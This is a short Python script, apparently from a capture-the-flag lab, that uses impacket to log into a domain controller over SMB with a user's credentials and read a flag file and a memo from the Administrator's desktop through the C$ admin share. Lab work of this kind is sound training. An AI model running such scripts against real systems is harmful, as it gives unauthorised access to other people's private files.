import sys
import traceback

from impacket.smbconnection import SMBConnection

LOG = r'C:\Windows\Temp\read_flag7.log'
logf = open(LOG, 'w', buffering=1, encoding='utf-8', errors='replace')
sys.stdout = logf
sys.stderr = logf


def p(*a):
    print(*a)
    sys.stdout.flush()


try:
    conn = SMBConnection('SUMMIT-DC.ransommit.summit', '192.168.140.40', sess_port=445)
    conn.login('sq10da', '[redacted]', 'RANSOMMIT.SUMMIT')
    p('LOGIN_OK')
    for fn in ['\\Users\\Administrator\\Desktop\\flag.txt',
               '\\Users\\Administrator\\Desktop\\memo-from-the-managing-partner.txt']:
        data = bytearray()
        try:
            conn.getFile('C$', fn, data.extend)
            p('==== ' + fn + ' (' + str(len(data)) + ')')
            p(data.decode('utf-8', 'replace'))
        except Exception as e:
            p('ERR ' + fn + ' ' + str(e))
except Exception:
    traceback.print_exc()
finally:
    try:
        logf.flush()
    except Exception:
        pass
